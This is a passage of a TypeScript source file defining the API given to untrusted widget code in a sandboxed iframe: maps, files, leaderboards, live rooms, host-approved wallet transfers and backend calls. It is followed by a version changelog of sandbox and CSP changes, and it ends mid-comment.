// The widget sandbox: the static HTML document that runs generated (untrusted)
// widget code inside an opaque-origin `sandbox="allow-scripts"` iframe. It can't
// reach the parent document, cookies, localStorage, or IndexedDB — all market
// data and trading flows over the postMessage bridge (see useWidgetBridge).
//
// Kept here, framework-free, so the iframe glue is lintable / testable and
// WidgetRuntime.vue stays thin.

import type { WidgetDataApi } from '~/connections/contract'
import { REPL_RUNTIME_SRC } from '~/widgets/replRuntime'
import { canonicalTree, type WidgetFile } from '~/widgets/files'
import { linkableFiles } from '~/widgets/moduleGraph'
import type { WidgetTheme } from '~/widgets/theme'
import type { ScoreBoard, ScoreEntry, ScoreMe, ScoreSubmitResult, ScoresPeriod } from '~/widgets/scores'

/** The person currently viewing/running a widget — sourced from the host's own
 *  auth session, never something widget code can set. Absent fields are null
 *  rather than omitted, so widget code can rely on the shape without a guard on
 *  each property (only on ctx.user itself, which is null when signed out). */
export interface WidgetUser {
  id: string
  username: string | null
  name: string | null
  avatarUrl: string | null
}

/** One recorded ctx.usage entry, joined with the recording player's public
 *  profile fields — enough to render a leaderboard row and link to their profile
 *  (e.g. `/${username}`). */
export interface WidgetUsageEntry {
  userId: string
  username: string | null
  name: string | null
  avatarUrl: string | null
  data: Record<string, unknown>
  updatedAt: number
}

/** One shared key on a public widget's live room board. */
export interface WidgetRoomItem {
  key: string
  value: unknown
  /** Who created the key (a profile id) — null when that account is gone. */
  authorId: string | null
  updatedAt: number
}

/** A participant currently present in a public widget's live room. Same
 *  all-null-not-omitted shape as WidgetUser. */
export interface WidgetRoomMember {
  id: string
  username: string | null
  name: string | null
  avatarUrl: string | null
}

/** The room's standing for the CURRENT viewer. audience is null when the
 *  widget has no room at all (not published, or never enabled). */
export interface WidgetRoomInfo {
  enabled: boolean
  audience: 'everyone' | 'followers' | 'friends' | 'friend_tag' | null
  canJoin: boolean
}

/** One geocoder match — a place resolved to real coordinates. `precision` is the
 *  provider's own claim about the match ('ROOFTOP' = an exact street address,
 *  'APPROXIMATE' = a region centroid), passed through so a widget can distinguish
 *  a precise pin from a country-sized guess rather than plotting both alike. */
export interface MapPlace {
  formattedAddress: string
  lat: number
  lng: number
  types: string[]
  placeId: string
  precision: string
}

/** Outcome of a widget-proposed wallet transaction. 'declined' (the user said
 *  no) and 'unavailable' (no signing wallet in this browser) are expected
 *  states a widget must render gracefully, not errors. */
export interface WalletTransferResult {
  status: 'approved' | 'declined' | 'unavailable' | 'failed'
  signature?: string
  error?: string
}

/** What a widget's published HTTP API declares (ctx.api.info()). */
export interface WidgetApiInfo {
  enabled: boolean
  slug?: string
  endpoints: unknown[]
}

/** A member of an APP widget (one that ships a backend). Same all-null-not-
 *  omitted shape as WidgetUser, plus the standing the backend gave them. */
export interface WidgetAppMember {
  id: string
  username: string | null
  name: string | null
  avatarUrl: string | null
  /** 'owner' | 'admin' | 'member' — the manifest's membership roles. */
  role: string
  /** 'active' | 'pending' | 'banned' … — null-free; 'active' is the usual. */
  status: string
}

/** One member present on an app channel right now (ctx.realtime.presence). Who
 *  is HERE, not who belongs — that is ctx.app.members(). */
export interface WidgetAppPresenceMember {
  id: string
  username: string | null
  name: string | null
  avatarUrl: string | null
}

/** Which deployment this copy of an app widget talks to. `deploymentId` is
 *  null when nothing is deployed (then every backend call resolves null). */
export interface WidgetAppTargetInfo {
  target: 'canonical' | 'own'
  deploymentId: string | null
  live: boolean
}

/** One row of an app collection as ctx.db.query returns it. */
export interface WidgetDbRow {
  id: string
  data: Record<string, unknown>
  createdBy: string | null
  createdAt: number
  updatedAt: number
}

/** The bounded read DSL the FRONTEND can run (the backend's ctx.db has more). */
export interface WidgetDbQuery {
  /** Equality only: `{ status: 'open', owner: ctx.user.id }`. Any other
   *  operator rejects — run that query from the backend. */
  where?: Record<string, unknown>
  /** `'field'`, `'-field'` (descending) or `{ field, dir }`. `createdAt` /
   *  `updatedAt` sort on the row timestamps; anything else sorts on the JSON
   *  field as TEXT. */
  sort?: string | { field: string; dir?: 'asc' | 'desc' }
  /** 1–200, default 50. */
  limit?: number
  /** The `cursor` a previous page returned; omit for the first page. */
  cursor?: string | null
}

export interface WidgetDbPage {
  rows: WidgetDbRow[]
  /** Pass back as `cursor` for the next page; null when this was the last. */
  cursor: string | null
}

/** The context object passed to a widget's exported `render` function. */
export interface RenderCtx {
  mount: HTMLElement
  data: WidgetDataApi
  embed: {
    media: (params: { url: string; title?: string }) => Promise<unknown>
    web: (params: { url: string; title?: string }) => Promise<unknown>
    camera: (params?: { title?: string; facingMode?: 'user' | 'environment' }) => Promise<unknown>
    pc: (params: { vmId: string; title?: string }) => Promise<unknown>
    /** Reserved for the app's own Phone element (utils/dashboard/phoneWidget):
     *  shows the cloud Android phone `id` names. Generated code never calls it. */
    phone: (params: { id: string; title?: string }) => Promise<unknown>
    /** Show one of the widget's own FILES (an uploaded image, video, MP3, PDF, Word or
     *  Excel document — `assets/report.pdf`) in the host's viewer, over the whole widget.
     *  The viewer has an Edit button for the owner. See ctx.files for reading the bytes. */
    file: (path: string | { path: string; title?: string }) => Promise<unknown>
    clear: () => Promise<unknown>
  }
  /** The widget's own FILES — images, video, MP3, PDF, Word and Excel documents the user
   *  uploaded into it (they live under `assets/` in the widget's tree as pointers; the bytes
   *  are in storage). Paths are display paths: `assets/report.pdf`. */
  files: {
    /** Every file the widget holds. */
    list: () => Promise<Array<{ path: string; name: string; kind: 'image' | 'video' | 'audio' | 'pdf' | 'word' | 'excel'; mime: string; size: number }>>
    /** A URL to put in an <img>/<video>/<audio> src. */
    url: (path: string) => Promise<string>
    /** The bytes: an ArrayBuffer (default), `{ as: 'text' }` or `{ as: 'blob' }`. */
    read: (path: string, opts?: { as?: 'arrayBuffer' | 'text' | 'blob' }) => Promise<ArrayBuffer | string | Blob>
    /** Let the user choose files (call it from a click). `accept`: kinds ('image', 'video',
     *  'audio', 'pdf', 'word', 'excel') or extensions ('.png'). Resolves the files added. */
    pick: (opts?: { accept?: string | string[]; multiple?: boolean }) => Promise<Array<{ path: string; name: string; kind: string; mime: string; size: number }>>
    /** Store a file the widget produced (a Blob, ArrayBuffer, typed array or string) at
     *  `assets/<name>.<ext>` — replacing one already there. */
    save: (path: string, data: Blob | ArrayBuffer | ArrayBufferView | string, opts?: { name?: string }) => Promise<{ path: string; name: string; kind: string; mime: string; size: number }>
    remove: (path: string) => Promise<boolean>
    /** Open a file in the host's full-screen viewer (its owner can edit it there). */
    open: (path: string, opts?: { edit?: boolean }) => Promise<boolean>
    /** Called with the new list whenever the widget's files change. Returns an unsubscribe. */
    onChange: (cb: (files: unknown[]) => void) => () => void
    /** Accept files DROPPED on the widget (they are added to its files first). Returns an
     *  unsubscribe. */
    onDrop: (cb: (files: unknown[]) => void) => () => void
  }
  /** The app theme palette. Updated IN PLACE when the theme changes, so reading
   *  ctx.theme.colors at any time returns the current value. */
  theme: WidgetTheme
  /** Register a callback fired when the app theme changes (e.g. a color tweak in
   *  Appearance) WITHOUT the widget being torn down. ctx.theme is updated first,
   *  then each callback runs with the new theme — use it to repaint charts/canvas
   *  that cached colors. Returns an unsubscribe. Widgets that read ctx.theme.colors
   *  live (via CSS/inline styles) don't need this. */
  onThemeChange: (cb: (theme: WidgetTheme) => void) => () => void
  /** Register a callback fired when the widget becomes visible again after its
   *  screen was hidden. While off-screen the host PAUSES the widget's live data
   *  (subscriptions stop polling) but keeps the widget mounted; on return the
   *  subscriptions resume (the latest bar catches up automatically) and this fires
   *  so the widget can refetch history to fill any gap that opened while paused.
   *  Returns an unsubscribe. Subscribe-only widgets usually don't need it. */
  onResume: (cb: () => void) => () => void
  /** True while the widget's screen is off-view. The host has paused its live data and
   *  parked its requestAnimationFrame loops; its OWN timers (setInterval/setTimeout) keep
   *  running unless it stops them — check this before doing periodic work, and use onPause
   *  / onResume to stop and restart a poll loop. Always false for a widget on the screen
   *  that is up. */
  readonly paused: boolean
  /** Register a callback fired when the widget's screen goes off-view — the mirror of
   *  onResume. Use it to clear polling timers and close sockets nobody is looking at;
   *  restart them in onResume. Returns an unsubscribe. */
  onPause: (cb: () => void) => () => void
  /** Persisted runtime state for this widget, restored across reloads. `{}` on
   *  first run. Read it to restore the last selection; write via setState. */
  state: Record<string, unknown>
  /** Shallow-merge `patch` into ctx.state and persist it (debounced host-side).
   *  Call whenever a runtime selection should survive a refresh. */
  setState: (patch: Record<string, unknown>) => void
  /** Durable per-widget key/value items — for content the USER authored (todos,
   *  notes, saved entries). Each key is its own synced record: writes are
   *  journalled and survive tab closes and account switches, and two devices
   *  editing different keys merge instead of overwriting each other. Use
   *  ctx.state for ephemeral UI state (active tab, filter); use ctx.store for
   *  anything whose loss the user would notice. Values must be JSON-serializable
   *  (≤64 KB each). */
  store: {
    put: (key: string, value: unknown) => Promise<boolean>
    get: (key: string) => Promise<unknown | null>
    list: () => Promise<{ key: string; value: unknown; updatedAt: number }[]>
    delete: (key: string) => Promise<boolean>
  }
  onCleanup: (fn: () => void) => void
  /** Broadcast a semantic event so linked widgets can react (see Links). */
  emit: (topic: string, payload?: unknown) => void
  /** Subscribe to events delivered from a linked widget. Returns an unsubscribe. */
  on: (topic: string, handler: (payload: unknown) => void) => () => void
  /** Build a safe, CSP-allowed URL for an external image, so `<img src="...">` (or a
   *  CSS background-image / canvas drawImage) actually loads. A raw
   *  `<img src="https://some-external-host/...">` is BLOCKED by the sandbox CSP and
   *  renders broken — always wrap an external image URL through this before using
   *  it as a src. Synchronous: it just builds a URL, no network round trip here. */
  image: (url: string) => string
  /** Build a safe, CSP-allowed URL for an external VIDEO file, so a widget can mount
   *  its OWN `<video>` (custom player, frame-synced overlay, canvas frame analysis)
   *  instead of the host-rendered `ctx.embed.media()` overlay. A raw
   *  `<video src="https://some-external-host/...">` is BLOCKED by the sandbox CSP
   *  (there is no media-src allowance for arbitrary hosts) and never plays — always
   *  wrap an external video URL through this first. Synchronous: it just builds a
   *  URL: `<video>` does the actual fetching/buffering/range-requests itself once
   *  given the src, same as any normal video load. Supports Range requests, so
   *  scrubbing works. The response is CORS-open, so `ctx2d.drawImage(videoEl, ...)`
   *  + `getImageData()` work without a tainted-canvas error — set
   *  `video.crossOrigin = 'anonymous'` before setting `src` to read pixels. */
  video: (url: string) => string
  /** An external AUDIO url, proxied to a URL a widget's own `<audio>` (or Web Audio
   *  `decodeAudioData`) can actually load — an mp3/m4a/ogg/wav/flac clip, a podcast
   *  episode, a birdsong sample on a map pin. Same route and same rules as ctx.video():
   *  Range requests are forwarded so seeking works, and the response is CORS-open so
   *  reading the samples (an analyser, a waveform) is not blocked. Set
   *  `audio.crossOrigin = 'anonymous'` before `src` when you intend to read the signal.
   *  A raw `<audio src="https://...">` is blocked by media-src and stays silent. */
  audio: (url: string) => string
  /** In-widget raster maps (Leaflet or similar), with your own drawing layers —
   *  markers, polygons, heatmaps — via that library's own APIs. Distinct from
   *  ctx.embed.web(), which renders a full external map PAGE with no programmatic
   *  access. Like ctx.image()/ctx.video(), this is always present — a deployment
   *  with no map tile provider configured fails at the PER-TILE request (a broken
   *  tile), not by making ctx.map itself absent; handle that the same way you would
   *  any other empty/error data state. */
  map: {
    /** A tile URL TEMPLATE with literal `{z}`/`{x}`/`{y}` tokens — exactly what
     *  `L.tileLayer(url, opts)` expects; Leaflet substitutes them per tile. Pass an
     *  optional style id (see the MAPS section of your instructions for the
     *  allowed list); omitting it uses the deployment default. Synchronous — it
     *  just builds a URL string, no await needed. ALREADY THEME-AWARE: it folds in
     *  the app's current light/dark mode automatically, so a first render is
     *  correctly themed with no extra code. It is NOT reactive on its own — a tile
     *  layer created from an earlier call keeps its original URL until you refresh
     *  it; call this again and `layer.setUrl(...)` the result inside
     *  ctx.onThemeChange to repaint an already-mounted map when the mode flips. */
    tileUrl: (style?: string, opts?: { scale?: 1 | 2; date?: string }) => string
    /** Attribution text you MUST pass to the tile layer's `attribution` option —
     *  required by the tile provider's terms, not optional polish. This is the EARTH
     *  attribution; for a non-Earth body use attributionFor(style), since crediting
     *  Google for a NASA lunar mosaic is simply wrong. */
    attribution: string
    /** Attribution for a specific style — the only correct choice when the style may
     *  be one of the celestial bodies. */
    attributionFor: (style: string) => string
    /** The highest zoom the tile source serves — pass it as Leaflet's `maxZoom` so
     *  the map lets the user get all the way down to street level instead of
     *  stopping at Leaflet's own default of 18. Earth only; celestial mosaics are
     *  much shallower, so use maxZoomFor(style) when the style can vary. */
    maxZoom: number
    /** The zoom ceiling for a specific style (Earth 22, Moon 8, Mars 7). Past it the
     *  provider 404s every tile. */
    maxZoomFor: (style: string) => number
    /** The deepest zoom whose tiles are REAL for a style, as Leaflet's
     *  `maxNativeZoom`. Different from maxZoomFor: this is where the imagery runs
     *  out, not where zooming stops. Pass BOTH — Leaflet then keeps zooming to
     *  maxZoom and upscales the deepest real tile, instead of the aerial provider
     *  answering a grey "Map data not yet available" placeholder past its own
     *  ceiling. Only the imagery styles have one below their zoom ceiling. */
    maxNativeZoomFor: (style: string) => number
    /** A tile URL TEMPLATE for the place/boundary LABEL overlay — a second, transparent
     *  tile layer you add ON TOP of 'satellite' or 'hybrid' so the viewer can read the
     *  street and place names off the imagery. Add it whenever you show aerial imagery:
     *  where the base imagery already carries its own labels this serves fully
     *  transparent tiles and costs nothing, so one recipe is correct everywhere and
     *  names never render twice. Nothing to branch on. */
    labelsUrl: () => string
    /** Non-Earth bodies ctx.map can render, e.g. ['moon', 'mars']. */
    bodies: string[]
    /** NASA Earth-observation layers, e.g. ['earth', 'earth-night', 'earth-sst',
     *  'bluemarble']. 'earth' and 'earth-sst' take an ISO `date` in tileUrl's options
     *  and have daily imagery back to 2000. */
    earthLayers: string[]
    /** True when a style's tiles are EPSG:4326 512px rather than Web Mercator 256px —
     *  i.e. every body and Earth-observation layer. Those need Leaflet
     *  `crs: L.CRS.EPSG4326` AND `tileSize: 512`; without both the map renders with
     *  wrong geometry while still looking plausible. */
    isGeographic: (style: string) => boolean
    /** Deep-sky survey ids ctx.map can serve, e.g. ['dss', '2mass', 'wise', …]. */
    skySurveys: string[]
    /** The HiPS BASE url for a sky survey. Hand it to a HiPS client (Aladin Lite),
     *  which appends `Norder<n>/Dir<d>/Npix<p>.jpg` itself. NOT an {z}/{x}/{y}
     *  template — the sky is tiled with HEALPix, not a rectangular grid, so this
     *  cannot go into L.tileLayer. */
    skyUrl: (survey: string) => string
    /** Attribution for a sky survey — a licensing requirement, like the map ones. */
    skyAttributionFor: (survey: string) => string
    /** A ground-level Street View image URL for a coordinate, ready to drop into
     *  `<img src="...">` (a popup photo, a detail panel). Synchronous — it just
     *  builds a URL, same as ctx.image(). `heading` is optional and usually best
     *  omitted: leaving it out points the camera AT your coordinate, while 0 means
     *  due north and will often face a wall. */
    streetViewUrl: (params: {
      lat: number
      lng: number
      heading?: number
      pitch?: number
      /** Horizontal field of view, 10-120 degrees. Lower is more zoomed in. */
      fov?: number
      width?: number
      height?: number
    }) => string
    /** Whether Street View imagery exists at a coordinate, and when it was captured.
     *  FREE and unmetered upstream, unlike the image itself — ask this first when
     *  you are about to render many locations, so places with no coverage get a real
     *  empty state instead of a paid-for grey placeholder. */
    streetViewAt: (params: { lat: number; lng: number }) => Promise<{
      available: boolean
      lat: number | null
      lng: number | null
      /** Capture month, e.g. '2019-07', when the provider reports it. */
      capturedAt: string | null
      panoId: string | null
    }>
    /** Resolve a place name or street address to real coordinates. ALWAYS prefer
     *  this over coordinates recalled from memory: a remembered lat/lng is wrong
     *  often enough to matter and fails invisibly (the pin just lands somewhere
     *  else, and the map still looks correct). Resolves `[]` when there is no such
     *  place — that is an answer, not an error. */
    geocode: (query: string) => Promise<MapPlace[]>
    /** The inverse: name the place at a coordinate. */
    reverseGeocode: (lat: number, lng: number) => Promise<MapPlace[]>
  }
  /** The person currently viewing/running THIS widget — not necessarily its
   *  author. For a published widget someone else installed, this is that
   *  installer's identity. null when nobody is signed in (a public preview on a
   *  community/profile page reachable while signed out). Always guard for null. */
  user: WidgetUser | null
  /** Cross-player data for a PUBLISHED widget — the channel behind a
   *  leaderboard/ranking. A no-op for a private or not-yet-published widget:
   *  record() resolves false and list() resolves [] rather than rejecting, since
   *  that is an expected state, not an error. */
  usage: {
    /** Upsert THIS viewer's own entry (e.g. `{ score, level }`). Must be
     *  JSON-safe and small (a few KB). Resolves false when it did not apply —
     *  nobody signed in, or this widget is not a published lineage. */
    record: (data: Record<string, unknown>) => Promise<boolean>
    /** Every recorded entry across ALL players of this published widget — what a
     *  leaderboard renders. Empty for a private/unpublished widget. */
    list: (opts?: { limit?: number }) => Promise<WidgetUsageEntry[]>
  }
  /** The WORLD LEADERBOARD of a mini-game, shared by everyone playing the same
   *  game (every copy of this widget's lineage, however it was installed). The
   *  host names the game; widget code only hands over numbers. Integer scores,
   *  higher is better. Nothing rejects for an expected state — signed out,
   *  offline, a widget with no board — read `ok` / `available` instead. */
  scores: {
    /** Record a finished game's score for the viewer. The board keeps each
     *  player's best (all time and this week). On the phone, a score sent while
     *  offline resolves `{ ok: true, queued: true }` and is sent later. */
    submit: (score: number) => Promise<ScoreSubmitResult>
    /** The top N (default 10, max 50) and the viewer's place, in one read. */
    board: (opts?: { period?: ScoresPeriod; limit?: number }) => Promise<ScoreBoard>
    /** The top N rows: `{ rank, userId, name, handle, avatar, score, at, me }`. */
    top: (limit?: number, opts?: { period?: ScoresPeriod }) => Promise<ScoreEntry[]>
    /** The viewer's place: `{ rank, total, best, at }` (rank/best null before a
     *  first score), or null when signed out. */
    me: (opts?: { period?: ScoresPeriod }) => Promise<ScoreMe | null>
    /** Draw a ready-made board (tabs, top N, "You are #N of M") into `el`, in the
     *  app's theme colours. Call `refresh()` after a submit. */
    render: (el: HTMLElement, opts?: {
      period?: ScoresPeriod
      limit?: number
      tabs?: boolean
      title?: string
      format?: (score: number) => string
      labels?: Record<string, string>
    }) => { refresh: () => Promise<ScoreBoard | null>; setPeriod: (p: ScoresPeriod) => Promise<ScoreBoard | null>; destroy: () => void }
  }
  /** The LIVE ROOM of a public widget: one shared key/value board plus realtime
   *  events and presence, shared by everyone running any installed copy of the
   *  same published widget (the audience is scoped by its author). Unlike
   *  ctx.store (private to this viewer) and ctx.usage (one self-written row per
   *  player), room keys are SHARED MUTABLE state any participant may overwrite
   *  or delete. Every call resolves false/[]/null — never rejects — when there
   *  is no active room (unpublished widget, room disabled, viewer outside the
   *  audience, nobody signed in). */
  room: {
    /** Whether this widget has a live room and whether THIS viewer may join. */
    info: () => Promise<WidgetRoomInfo>
    /** One shared key as an ITEM (read `.value`) — null when absent/removed. */
    get: (key: string) => Promise<WidgetRoomItem | null>
    /** Shared keys as items, `key`-ordered. At most 200 rows (default 100). */
    list: (opts?: { prefix?: string; limit?: number }) => Promise<WidgetRoomItem[]>
    /** Upsert one shared key (JSON-safe, ≤8 KB). First active call asks the
     *  viewer to join the live session; resolves false if they decline — or if
     *  the room already holds its maximum of 400 live keys. */
    put: (key: string, value: unknown) => Promise<boolean>
    delete: (key: string) => Promise<boolean>
    /** Fire an ephemeral event to everyone currently in the room (not stored,
     *  not replayed — use put() for anything that must survive a reload). The
     *  event name must be ≤64 chars; longer resolves false. */
    send: (event: string, payload?: unknown) => Promise<boolean>
    /** Receive ephemeral events from OTHER participants — your own send() is
     *  never echoed back. Returns unsubscribe. */
    on: (event: string, handler: (payload: unknown, from: WidgetRoomMember | null) => void) => () => void
    /** Fires when any participant puts/deletes a shared key. The delivered item
     *  carries `deleted: true` for removals. Returns unsubscribe. */
    onChange: (handler: (item: WidgetRoomItem & { deleted?: boolean }) => void) => () => void
    /** Who is in the room right now (participants who consented to presence). */
    members: () => Promise<WidgetRoomMember[]>
    /** Fires with the full roster whenever someone joins or leaves. */
    onMembers: (handler: (members: WidgetRoomMember[]) => void) => () => void
  }
  /** The viewer's connected crypto wallet. Reading the address requires the
   *  viewer's one-time consent for this widget; proposeTransfer shows a host
   *  approval sheet OUTSIDE the sandbox for EVERY call — widget code can never
   *  sign, send, or fake an approval; it only receives the outcome. */
  wallet: {
    /** The connected wallet's public address, or null (no wallet, or the
     *  viewer declined to share it with this widget). */
    address: () => Promise<string | null>
    /** Propose a REAL USDC transfer on Solana. The host renders the approval
     *  sheet and, on approval, builds + signs + sends via the viewer's own
     *  wallet. Resolves 'unavailable' when no signing wallet exists in this
     *  browser (common on mobile). */
    proposeTransfer: (params: { to: string; amountUsdc: number; reason?: string; paymentId?: string }) => Promise<WalletTransferResult>
  }
  /** Call a PUBLISHED widget API — this widget's own or another author's —
   *  through the host, which makes the request with the viewer's real session
   *  (the sandbox cannot: its requests carry no cookies). Paths are PARTS, never
   *  a URL. Rejects with the API's own message on failure. */
  api: {
    /** `get('alice/btc-tracker/quotes/latest', { symbol })` — a foreign API. */
    get: (path: string, params?: Record<string, unknown>) => Promise<unknown>
    post: (path: string, body?: Record<string, unknown>) => Promise<unknown>
    /** This widget's OWN API: the path is just `'<controller>/<endpoint>'`. */
    self: (path: string, params?: Record<string, unknown>) => Promise<unknown>
    selfPost: (path: string, body?: Record<string, unknown>) => Promise<unknown>
    /** What this widget publishes; `enabled: false` when it has no API. */
    info: () => Promise<WidgetApiInfo>
  }
  /** The widget's OWN BACKEND (an app widget: `app.json` + `backend/`). The host
   *  picks the deployment this copy targets (the author's canonical one, or the
   *  viewer's own) and makes the call with the viewer's session. Resolves `null`
   *  when there is nothing to call — no deployment is live, the viewer is signed
   *  out, or the route refuses them — and REJECTS with the backend's own message
   *  when the route threw or does not exist (an author bug to render and fix). */
  backend: {
    /** `call('quote', { symbol })` runs `api.quote(ctx, input)` of backend/index.js. */
    call: (name: string, input?: unknown) => Promise<unknown>
  }
  /** The app's membership. Every call resolves to its empty value (`null` /
   *  `false` / `[]`) in an environmental state — signed out, not deployed, not
   *  a member — never rejects for those. */
  app: {
    /** The viewer's standing in this app, or null (signed out / not a member). */
    me: () => Promise<WidgetAppMember | null>
    /** Ask to join. The HOST asks the viewer first (a consent modal outside the
     *  sandbox); resolves false when they decline or the app is closed. */
    join: () => Promise<boolean>
    /** The members list, as the manifest allows the viewer to see it. */
    members: (opts?: { limit?: number }) => Promise<WidgetAppMember[]>
    /** Which deployment this copy talks to. Answered locally, no round trip. */
    target: () => Promise<WidgetAppTargetInfo>
  }
  /** Events the BACKEND publishes on one of the app's declared channels
   *  (`ctx.realtime.publish` on the server). Never replayed: nothing that
   *  happened while this widget was paused or unmounted arrives later, so a
   *  widget that renders state re-reads it with ctx.db.query in ctx.onResume.
   *  Subscribing to an undeclared channel, or one the viewer may not hear,
   *  silently delivers nothing. Returns an unsubscribe. */
  realtime: {
    subscribe: (channel: string, handler: (event: string, payload: unknown, from: string | null, at: number) => void) => () => void
    /** Send an event to every OTHER viewer subscribed to `channel`, as this
     *  member — only on a channel app.json declares `publish: 'members'`.
     *  Resolves false when it did not apply (signed out, nothing deployed, not a
     *  member, the channel is not open to members); REJECTS for an event name
     *  over 64 characters or a payload that is not JSON or over 8 KB. `from` is
     *  the sender's own claim: a move or a score that must be trusted goes
     *  through a backend route that checks ctx.auth and publishes itself. */
    publish: (channel: string, event: string, payload?: unknown) => Promise<boolean>
    /** Who is on `channel` right now, pushed on every arrival and departure.
     *  The host presents the viewer only on a `publish: 'members'` channel and
     *  only while they are a member; otherwise the handler receives `[]` once.
     *  Returns an unsubscribe (the last one withdraws the viewer). */
    presence: (channel: string, handler: (members: WidgetAppPresenceMember[]) => void) => () => void
  }
  /** READ the app's collections (the backend's ctx.db writes them). Executed by
   *  the host as a row-level-secured select, so a collection the manifest marks
   *  `read: 'backend'` answers an empty page here. Environmental states resolve
   *  `{ rows: [], cursor: null }`; a query the client cannot run (a non-equality
   *  `where`, a bad field) REJECTS — move that query into a backend route. */
  db: {
    query: (collection: string, q?: WidgetDbQuery) => Promise<WidgetDbPage>
  }
}

export type WidgetModule = {
  render: (ctx: RenderCtx) => void | Promise<void>
}

/** The context object passed to a Link's exported `connect` function. A Link is
 *  AI-generated glue that translates events between two widgets (A = source,
 *  B = target). It has no DOM, no data access — only the four wires below. */
export interface LinkCtx {
  /** Subscribe to events emitted by widget A. */
  fromA: (topic: string, handler: (payload: unknown) => void) => () => void
  /** Subscribe to events emitted by widget B (only fires when bidirectional). */
  fromB: (topic: string, handler: (payload: unknown) => void) => () => void
  /** Deliver an event into widget A. */
  toA: (topic: string, payload?: unknown) => void
  /** Deliver an event into widget B. */
  toB: (topic: string, payload?: unknown) => void
  onCleanup: (fn: () => void) => void
}

export type LinkModule = {
  connect: (ctx: LinkCtx) => void | Promise<void>
}

/** Stable per-(code, theme) string so Vue recreates the iframe on either change. */
export function hash(s: string): string {
  let h = 0
  for (let i = 0; i < s.length; i++) h = (Math.imul(31, h) + s.charCodeAt(i)) | 0
  return String(h)
}

// Bump when the static sandbox document changes in a way that should rebuild
// already-mounted iframes during HMR or long-lived sessions.
// v4: CSP resource directives narrowed from wildcard https to ASSET_ORIGINS.
// v5: added ctx.image()/ctx.user, and the app's own origin to img-src for the
// image proxy behind ctx.image().
// v6: added ctx.video() and a media-src directive (previously absent entirely, so
// <video> always fell back to default-src 'none') allowing the same origins as
// img-src, for the video proxy behind ctx.video().
// v7: forward 'securitypolicyviolation' events to the Logs tab — a blocked resource
// (raw external img/video src, disallowed import(), a direct fetch()) previously
// failed with nothing to see there, since it isn't a thrown 'error' or
// 'unhandledrejection'.
// v8: added ctx.map (tileUrl()/attribution) for an in-widget Leaflet map — no CSP
// change needed, tiles load as plain <img> requests against the app's own origin,
// already allowed in img-src for ctx.image().
// v9: added ctx.data.customApi() (the 'custom_api' venue) — reuses the existing
// data:request RPC, no new message type or CSP change.
// v10: ctx.map.tileUrl() now folds in the widget's live currentTheme.dark as a
// `dark=1` query flag — the tile proxy resolves the actual light/dark upstream
// style server-side (see DARK_STYLE_VARIANT in mapTileAccess.ts), so a widget gets
// correctly-themed tiles on first render with zero extra code. No CSP change.
// v11: added ctx.room (the shared live board + realtime deliveries of a public
// widget — room:request/room:subscribe up, room:deliver down) and ctx.wallet
// (host-approved transaction proposals — wallet:request). No CSP change: both
// are pure postMessage RPCs, the host owns every credential and approval.
// v12: added ctx.data.scrape() (a SCRAPING venue, e.g. Firecrawl) — reuses the
// existing data:request RPC, no new message type or CSP change.
// v13: ctx.map's tile provider moved from MapTiler to Google Maps Platform (Map
// Tiles API) server-side — only the attribution string here changed, tileUrl()'s
// shape and the dark=1 flag are untouched, still no CSP change.
// v14: runaway-requestAnimationFrame guard — a widget loop that re-arms itself
// more than once per frame (2^n callback growth) used to freeze the whole app,
// since sandboxed srcdoc iframes share the host page's main thread. Pending rAF
// callbacks are now capped per document; the excess is dropped with a one-time
// Logs warning. No CSP or message change.
// v15: rAF parks while paused — 'data:pause' (new message, sent when the widget's
// screen is off) stops dispatching animation frames; parked callbacks replay on
// 'data:resume'. Off-screen widgets no longer burn main-thread frames drawing
// into an invisible canvas. Frame callbacks are also self-timed: a sustained
// streak of over-budget frames logs once, because the host cannot attribute a
// long task to an iframe but the iframe can time itself.
// v16: capture() skips <img>/<source> whose URL is not data:/blob:. html-to-image
// inlines media via fetch(), which connect-src 'none' always blocks for http(s) —
// including ctx.image() proxy URLs — so attempting them only spammed the console.
// v17: link interception — a click on any <a href>/<area href> is reported up as
// 'site:open' (the RAW href attribute, the link's rect, its text, and whether a
// modifier was held) instead of dying in the sandbox. Bubble phase, bails on
// defaultPrevented and on data-nexow-no-embed, so a widget's own anchor handlers
// are unaffected. No CSP change, and no new ctx surface — the widget cannot see
// what the host does with it.
// v18: connect-src is no longer 'none'. It now allows the app's OWN origin plus the
// module CDNs already trusted by script-src (see sandboxCsp for the full reasoning —
// in short, 'none' never actually blocked exfiltration, since ctx.data.http is a
// postMessage away, but it did block every legitimate use). Three things follow:
// capture() can inline proxied images and map tiles again (a screenshot of a map
// widget used to come out blank in exactly those regions); a CDN library can load its
// own runtime assets (stylesheets, wasm, workers); and WebGL/vector rendering paths —
// globe.gl, three.js, deck.gl, MapLibre over our raster tiles — become possible at
// all. The image/video/tile/streetview proxies answer with
// access-control-allow-origin, which is what makes a tile usable as a canvas texture
// rather than only as an <img>.
// v19: ctx.map grew from tileUrl()+attribution into a real map surface — 'hybrid' and
// 'traffic' styles, zoom to 22 (was 19; street level needs 20+), retina tiles via
// tileUrl(style, { scale: 2 }), maxZoom, streetViewUrl()/streetViewAt() for
// ground-level imagery, and geocode()/reverseGeocode() so a widget resolves an
// address instead of recalling coordinates from memory. streetViewAt/geocode are
// postMessage RPCs ('mapStreetViewAt'/'mapGeocode' on the existing data:request
// channel); the rest are URL builders like ctx.image(). No CSP change —
// /api/maps/streetview is on the app origin, already allowed in img-src.
// v20: ctx.map can render NON-EARTH bodies — 'moon' and 'mars' styles, proxied from
// NASA Trek's keyless WMTS (so they work with no Google key or billing at all).
// They are NOT drop-in replacements for an Earth style: the grid is EPSG:4326
// (2 columns x 1 row at level 0, so twice as wide as Mercator) and the zoom ceilings
// are shallow (Moon 8, Mars 7). A widget must pass Leaflet `crs: L.CRS.EPSG4326`
// or the map renders with wrong geometry while still looking plausible. Hence the
// new attributionFor(style)/maxZoomFor(style)/bodies members — one constant
// attribution would credit Google for a NASA lunar mosaic.
// v21: ctx.map.skyUrl(survey) — deep-sky HiPS surveys (DSS, 2MASS, AllWISE, Mellinger)
// proxied from CDS under our own origin, also keyless. Unlike every other tile source
// here it returns a survey BASE url, not a {z}/{x}/{y} template: the sky is tiled with
// HEALPix (Norder/Dir/Npix), so it belongs in a HiPS client (Aladin Lite) and cannot
// go into L.tileLayer at all.
// v22: NASA GIBS Earth-observation layers — 'earth' (MODIS true colour), 'earth-night'
// (VIIRS Black Marble), 'earth-sst', 'bluemarble'. Also keyless. The new thing they
